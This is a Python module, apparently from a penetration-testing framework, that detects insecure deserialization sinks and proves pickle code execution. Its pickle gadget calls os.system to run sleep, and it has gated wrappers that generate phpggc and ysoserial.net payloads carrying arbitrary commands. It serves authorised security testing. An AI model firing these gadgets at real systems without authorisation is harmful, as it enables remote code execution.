"""Insecure deserialization — prove the sink, then prove execution.

Two claims, kept apart:

  * `web.deserialize.detect` proves the parameter reaches a deserializer. It
    sends the value untouched, then a structurally corrupted copy. Only a
    parser that is actually invoked complains with a *deserialization* error
    (`unserialize(): Error at offset`, `pickle.UnpicklingError`,
    `StreamCorruptedException`). A 500 on its own is not evidence — a broken
    parameter value crashes plenty of apps without deserializing anything.

  * `web.deserialize.pickle_rce` proves code execution for Python pickle
    sinks: a pickle whose `__reduce__` runs `sleep` must cost seconds over its
    control, twice. The payload is built locally and only ever sleeps; nothing
    is written and no data is read back.

Both are HIGH risk: the second is an actual code-execution attempt, and the
first sends malformed serialized data. They run only under an explicit HIGH
ceiling.
"""

import base64
import os
import pickle
import re
import time
from urllib.parse import parse_qsl, urlparse

from actions.registry import action, ActionContext, ActionResult
from actions.web.http_util import (body as _body, dedupe_param,
                                   session_headers, status as _status)
from tools.external import phpggc_generate, ysoserial_generate
from tools.wrappers import curl

_ERROR_MARKERS = (
    # PHP
    "unserialize()", "error at offset", "__php_incomplete_class",
    "notice: unserialize", "unserialization",
    # Python
    "pickle.unpicklingerror", "unpicklingerror", "_pickle.",
    "cannot unpickle", "invalid load key",
    # Java
    "java.io.streamcorruptedexception", "invalidclassexception",
    "classnotfoundexception", "objectinputstream", "java.io.objectstream",
    # .NET
    "binaryformatter", "system.runtime.serialization",
    "serializationexception",
)

_JAVA_MAGIC = b"\xac\xed\x00"
_PY_MAGICS = (b"\x80\x02", b"\x80\x03", b"\x80\x04", b"\x80\x05")


class _Blind:
    """Pickle gadget for a *timing* proof: reduce executes sleep only."""

    def __init__(self, seconds: float):
        self.seconds = seconds

    def __reduce__(self):
        return (os.system, (f"sleep {self.seconds:g}",))


def _maybe_b64(value: str) -> bytes:
    try:
        raw = base64.b64decode(value, validate=True)
    except Exception:
        return b""
    return raw


def format_of(raw_bytes: bytes, text: str) -> str:
    """Name the serialization format, using bytes first and text second."""
    if raw_bytes.startswith(_JAVA_MAGIC):
        return "java"
    if raw_bytes.startswith(_PY_MAGICS):
        return "python"
    if raw_bytes.startswith(b"\x00\x01\x00\x00\x00"):
        return "dotnet"
    if re.search(r"(?:^|[;{])(?:[Osia]:\d+:|a:\d+:\{)", text):
        return "php"
    if text[:2] in ("rO0", "gAS", "AAE"):
        return "java" if text.startswith("rO0") else "unknown"
    return ""


def _tampers(value: str, fmt: str) -> list:
    """Structurally invalid copies — a non-deserializer does not care.

    Binary formats are usually carried base64-encoded in query strings and
    JSON. Decode first, corrupt the bytes, then re-encode so the server sees a
    malformed stream rather than a malformed base64 wrapper.
    """
    raw = _maybe_b64(value)
    if raw and fmt in ("python", "java", "dotnet"):
        def enc(data: bytes) -> str:
            return base64.b64encode(data).decode()

        out = [("truncated", enc(raw[:-8] or raw + b"X"))]
        if fmt == "python":
            out.append(("bad-opcode", enc(raw[:-4] + b"\x00\x00\x00\x00")))
            out.append(("bad-proto", enc(b"\x80\xff" + raw[2:])))
        elif fmt == "java":
            out.append(("corrupt-stream", enc(raw[:8] + b"AAAA" + raw[12:])))
        return out

    out = [("truncated", value[:-8] or value + "X")]
    if fmt == "php":
        lied, n = re.subn(r"s:(\d+):", lambda m: f"s:{int(m.group(1)) + 7}:",
                          value, count=1)
        if n:
            out.append(("length-lie", lied))
        out.append(("broken-object", value.rstrip("}") + "X"))
    elif fmt == "python":
        out.append(("bad-opcode", value[:-4] + "\x00\x00\x00\x00"))
        out.append(("bad-proto", "\x80\xff" + value[2:]))
    elif fmt == "java":
        out.append(("corrupt-stream", value[:8] + "AAAA" + value[12:]))
    return out


def _signature(text: str) -> str:
    low = str(text or "").lower()
    return next((m for m in _ERROR_MARKERS if m in low), "")


async def probe_deserialize_detect(fetch, value: str) -> dict:
    """Prove a deserialization sink over a caller-supplied fetcher.

    `fetch(value, timeout=15)` returns ``(elapsed_seconds, raw_curl_dict)``.
    The untouched value must not already produce a parser error; a tampered
    copy must produce a parser-specific error twice. A generic 500 never
    qualifies.
    """
    raw_bytes = _maybe_b64(value)
    fmt = format_of(raw_bytes, value)
    if not fmt:
        return {
            "confirmed": False, "confidence": "TENTATIVE",
            "error": "value does not look serialized (java/python/php/.net)",
        }

    _elapsed, baseline = await fetch(value, timeout=15)
    baseline_sig = _signature(_body(baseline))
    # The value must be accepted as-is: if the untouched form already errors,
    # the endpoint is not using it as serialized data.
    if baseline_sig:
        return {
            "confirmed": False, "confidence": "TENTATIVE",
            "error": (f"the untouched value already fails deserialization: "
                      f"{baseline_sig}"),
        }

    for label, tampered in _tampers(value, fmt):
        _elapsed, raw = await fetch(tampered, timeout=15)
        sig = _signature(_body(raw))
        if not sig:
            continue
        _elapsed, again = await fetch(tampered, timeout=15)
        if _signature(_body(again)) != sig:
            continue
        return {
            "confirmed": True, "confidence": "CONFIRMED",
            "data": {"format": fmt, "tamper": label, "error": sig,
                     "status": _status(raw)},
            "evidence": {"action": "web.deserialize.detect", "format": fmt,
                         "tamper": label, "deserializer_error": sig},
        }

    return {
        "confirmed": False, "confidence": "TENTATIVE",
        "error": "corrupting the value produced no deserialization-specific error",
    }


@action(
    id="web.deserialize.detect",
    risk="HIGH",
    detectability="medium",
    requires=["url", "param"],
    produces="VulnCandidate",
    idempotent=True,
    timeout=180,
    description=(
        "Prove a deserialization sink: a structurally corrupted serialized "
        "value must produce a parser-specific deserialization error that the "
        "untouched value does not."
    ),
    category="web",
)
async def deserialize_detect(ctx: ActionContext) -> ActionResult:
    url = str(ctx.params.get("url") or ctx.target or "").strip()
    param = str(ctx.params.get("param") or "").strip()
    value = str(ctx.params.get("value") or "").strip()
    if not url or not param:
        return ActionResult(False, error="url and param are required")
    if not value:
        value = dict(parse_qsl(urlparse(url).query,
                               keep_blank_values=True)).get(param, "")
    if not value:
        return ActionResult(False, error="no serialized value to test")

    # The action injects into the URL, so the default request is the one that
    # carries it; callers override when the endpoint insists on POST.
    method = str(ctx.params.get("method") or "GET").upper()
    headers = session_headers(ctx)
    identity = str(ctx.params.get("identity") or "").strip() or None

    async def fetch(candidate: str, timeout: int = 15):
        start = time.monotonic()
        kwargs = {"method": method, "headers": headers, "output": "full",
                  "follow_redirects": False, "timeout": timeout}
        if identity:
            kwargs["identity"] = identity
        raw = await curl(dedupe_param(url, param, candidate), **kwargs)
        return time.monotonic() - start, raw

    outcome = await probe_deserialize_detect(fetch, value)
    if not outcome.get("confirmed"):
        return ActionResult(False, confidence=outcome.get("confidence",
                                                         "TENTATIVE"),
                            error=outcome.get("error"))
    return ActionResult(
        True, confidence=outcome["confidence"],
        data={"url": url, "param": param, **outcome["data"]},
        evidence=outcome["evidence"],
    )


async def probe_pickle_rce(fetch, value: str, *, sleep_seconds: float = 6) -> dict:
    """Prove pickle code execution with a timing oracle over `fetch`.

    `fetch(candidate, timeout)` returns ``(elapsed_seconds, raw_curl_dict)``.
    A zero-second pickle is the control; a sleeping pickle must add at least
    60% of its own delay on two independent probes. Only `sleep` is executed.
    """
    raw = _maybe_b64(value)
    if not raw.startswith(_PY_MAGICS):
        if value and not raw:
            return {"confirmed": False, "confidence": "TENTATIVE",
                    "error": "value is not a pickle (raw or base64)"}
        return {"confirmed": False, "confidence": "TENTATIVE",
                "error": "value is not a Python pickle"}
    encoded = bool(_maybe_b64(value))

    def payload(seconds: float) -> str:
        blob = pickle.dumps(_Blind(seconds), protocol=4)
        return base64.b64encode(blob).decode() if encoded else blob.decode(
            "latin-1")

    seconds = float(sleep_seconds or 6)
    threshold = max(0.02, seconds * 0.6)

    async def timed(candidate: str) -> float:
        elapsed, _raw = await fetch(candidate, timeout=int(seconds) + 15)
        return elapsed

    # A zero-second pickle keeps the serialization path identical to the
    # sleeping one, so the delta is the sleep and not a parse failure.
    control = await timed(payload(0))
    slow_one = await timed(payload(seconds))
    slow_two = await timed(payload(seconds))
    if min(slow_one, slow_two) - control < threshold:
        return {
            "confirmed": False, "confidence": "TENTATIVE",
            "data": {"control_seconds": round(control, 2),
                     "probe_seconds": [round(slow_one, 2),
                                       round(slow_two, 2)]},
            "error": "pickle timing did not reproduce the sleep delay",
        }

    return {
        "confirmed": True, "confidence": "CONFIRMED",
        "data": {"format": "python-pickle",
                 "control_seconds": round(control, 2),
                 "probe_seconds": [round(slow_one, 2), round(slow_two, 2)]},
        "evidence": {
            "action": "web.deserialize.pickle_rce",
            "proof": (f"pickle reduce executed sleep "
                      f"({round(min(slow_one, slow_two) - control, 2)}s "
                      f"over control)"),
        },
    }


@action(
    id="web.deserialize.pickle_rce",
    risk="HIGH",
    detectability="high",
    requires=["url", "param"],
    produces="VulnCandidate",
    idempotent=True,
    timeout=180,
    description=(
        "Prove pickle code execution with a timing proof: a pickle whose "
        "reduce runs `sleep` must cost seconds over its control, twice. "
        "Nothing is read or written on the target."
    ),
    category="web",
)
async def pickle_rce(ctx: ActionContext) -> ActionResult:
    url = str(ctx.params.get("url") or ctx.target or "").strip()
    param = str(ctx.params.get("param") or "").strip()
    value = str(ctx.params.get("value") or "").strip()
    if not url or not param:
        return ActionResult(False, error="url and param are required")
    if not value:
        value = dict(parse_qsl(urlparse(url).query,
                               keep_blank_values=True)).get(param, "")

    method = str(ctx.params.get("method") or "GET").upper()
    headers = session_headers(ctx)
    identity = str(ctx.params.get("identity") or "").strip() or None
    seconds = float(ctx.params.get("sleep_seconds") or 6)

    async def fetch(candidate: str, timeout: int = 15):
        start = time.monotonic()
        kwargs = {"method": method, "headers": headers, "output": "full",
                  "follow_redirects": False, "timeout": timeout}
        if identity:
            kwargs["identity"] = identity
        raw = await curl(dedupe_param(url, param, candidate), **kwargs)
        return time.monotonic() - start, raw

    outcome = await probe_pickle_rce(
        fetch, value, sleep_seconds=seconds)
    if not outcome.get("confirmed"):
        return ActionResult(
            False, confidence=outcome.get("confidence", "TENTATIVE"),
            data=outcome.get("data") or {},
            error=outcome.get("error"))
    return ActionResult(
        True, confidence=outcome["confidence"],
        data={"url": url, "param": param, **outcome["data"]},
        evidence=outcome["evidence"],
    )


def _payload_gate(ctx: ActionContext) -> str:
    """Offline payload generation is opt-in behind chains.allow_high_risk.

    Returns "" when allowed, else the refusal reason. A missing config is a
    refusal, so a direct/manual invocation cannot bypass the gate.
    """
    config = getattr(ctx, "config", None) or {}
    chains = config.get("chains") if isinstance(config, dict) else None
    if not isinstance(chains, dict) or chains.get("allow_high_risk") is not True:
        return "payload generation is gated behind chains.allow_high_risk"
    return ""


@action(
    id="web.deserialize.phpggc",
    risk="HIGH",
    detectability="low",
    requires=["chain"],
    produces="GeneratedPayload",
    idempotent=True,
    timeout=60,
    description=(
        "Generate a PHPGGC gadget-chain payload OFFLINE as base64. Produces "
        "an artifact for manual deserialization testing; nothing is sent to "
        "the target. Requires chains.allow_high_risk; never auto-fired."
    ),
    category="web",
)
async def phpggc_payload(ctx: ActionContext) -> ActionResult:
    blocked = _payload_gate(ctx)
    if blocked:
        return ActionResult(False, error=blocked)
    chain = str(ctx.params.get("chain") or ctx.params.get("gadget")
                or "").strip()
    if not chain:
        return ActionResult(False, error="chain is required")
    result = await phpggc_generate(
        chain,
        function=str(ctx.params.get("function") or ""),
        arguments=str(ctx.params.get("arguments")
                      or ctx.params.get("argument") or ""),
        fast_destruct=bool(ctx.params.get("fast_destruct", False)),
    )
    if not result.get("available"):
        return ActionResult(False,
                            error=result.get("error") or "phpggc unavailable")
    if not result.get("payload"):
        return ActionResult(False,
                            error=result.get("error") or "phpggc produced no payload")
    return ActionResult(
        True, confidence="FIRM",
        data={
            "tool": "phpggc",
            "chain": result.get("chain"),
            "function": result.get("function"),
            "encoding": result.get("encoding", "base64"),
            "payload": result.get("payload"),
            "payload_bytes": result.get("payload_bytes"),
            "sha256": result.get("sha256"),
        },
        evidence={
            "generated_payload": True,
            "tool": "phpggc",
            "chain": chain,
            "encoding": "base64",
            "sha256": result.get("sha256"),
            "payload_bytes": result.get("payload_bytes"),
        },
    )


@action(
    id="web.deserialize.ysoserial",
    risk="HIGH",
    detectability="low",
    requires=["gadget"],
    produces="GeneratedPayload",
    idempotent=True,
    timeout=60,
    description=(
        "Generate a ysoserial.net payload OFFLINE as base64 for a chosen "
        "gadget/formatter/command. Produces an artifact for manual testing; "
        "nothing is sent to the target. Requires chains.allow_high_risk; "
        "never auto-fired."
    ),
    category="web",
)
async def ysoserial_payload(ctx: ActionContext) -> ActionResult:
    blocked = _payload_gate(ctx)
    if blocked:
        return ActionResult(False, error=blocked)
    gadget = str(ctx.params.get("gadget") or "").strip()
    if not gadget:
        return ActionResult(False, error="gadget is required")
    result = await ysoserial_generate(
        gadget,
        formatter=str(ctx.params.get("formatter") or "BinaryFormatter"),
        command=str(ctx.params.get("command") or ""),
    )
    if not result.get("available"):
        return ActionResult(False,
                            error=result.get("error") or "ysoserial unavailable")
    if not result.get("payload"):
        return ActionResult(False,
                            error=result.get("error") or "ysoserial produced no payload")
    return ActionResult(
        True, confidence="FIRM",
        data={
            "tool": "ysoserial.net",
            "gadget": result.get("gadget"),
            "formatter": result.get("formatter"),
            "encoding": result.get("encoding", "base64"),
            "payload": result.get("payload"),
            "payload_bytes": result.get("payload_bytes"),
            "sha256": result.get("sha256"),
        },
        evidence={
            "generated_payload": True,
            "tool": "ysoserial.net",
            "gadget": gadget,
            "formatter": result.get("formatter"),
            "encoding": "base64",
            "sha256": result.get("sha256"),
            "payload_bytes": result.get("payload_bytes"),
        },
    )
